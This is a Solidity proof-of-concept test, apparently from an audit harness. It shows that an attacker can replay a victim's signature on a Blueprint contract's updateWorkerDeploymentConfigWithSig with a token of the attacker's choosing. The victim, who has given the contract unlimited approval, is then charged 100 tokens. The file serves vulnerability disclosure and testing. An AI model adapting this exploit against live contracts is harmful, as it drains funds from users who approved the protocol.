// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC20 tokenA = new MockERC20();
        _configure(address(tokenA));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("L06-project");
        bytes32 requestID = _createDeployment(victim, pid, address(tokenA));

        string memory cfg = "updated-config";
        (bytes memory sig,) = generateSignature(pid, cfg, "app.crestal.network");

        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        assertEq(
            beforeBal - mockToken.balanceOf(victim),
            100e18,
            "victim not charged attacker-chosen token cost"
        );
    }

    function _configure(address tokenA) private {
        blueprint.addPaymentAddress(tokenA);
        blueprint.setCreateAgentTokenCost(tokenA, 0);
        blueprint.setUpdateCreateAgentTokenCost(tokenA, 0);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createDeployment(address victim, bytes32 pid, address tokenA)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0x1234),
            "https://server",
            tokenA
        );
    }
}
